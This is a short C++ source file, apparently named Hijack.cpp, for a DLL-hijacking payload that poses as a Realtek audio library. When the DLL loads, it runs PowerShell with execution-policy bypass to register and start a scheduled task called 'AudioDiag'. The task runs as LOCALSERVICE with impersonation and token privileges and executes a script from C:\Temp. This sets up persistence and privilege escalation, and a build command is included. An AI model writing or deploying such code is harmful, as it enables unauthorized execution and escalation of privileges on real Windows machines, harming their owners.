#include <windows.h>

// x86_64-w64-mingw32-g++ -shared -o RtkNNSpeedUp.dll Hijack.cpp -lws2_32 -static

BOOL WINAPI DllMain(HANDLE hDll, DWORD dwReason, LPVOID lpReserved)
{
     if (dwReason == DLL_PROCESS_ATTACH)
    {
        system("powershell -ep bypass -c \""
        "[String[]]$Privs = 'SeAssignPrimaryTokenPrivilege','SeAuditPrivilege','SeChangeNotifyPrivilege','SeCreateGlobalPrivilege','SeImpersonatePrivilege','SeIncreaseQuotaPrivilege';"
        "$Principal = New-ScheduledTaskPrincipal -UserId 'LOCALSERVICE' -LogonType ServiceAccount -RequiredPrivilege $Privs;"
        "$Action = New-ScheduledTaskAction -Execute 'powershell.exe' -Argument '-ep bypass -f C:\\Temp\\diag.ps1';"
        "Unregister-ScheduledTask -TaskName 'AudioDiag' -Confirm:$false -ErrorAction SilentlyContinue;"
        "Register-ScheduledTask -TaskName 'AudioDiag' -Action $Action -Principal $Principal -Force;"
        "Start-ScheduledTask -TaskName 'AudioDiag'"
        "\"");
    }
    return TRUE;
}


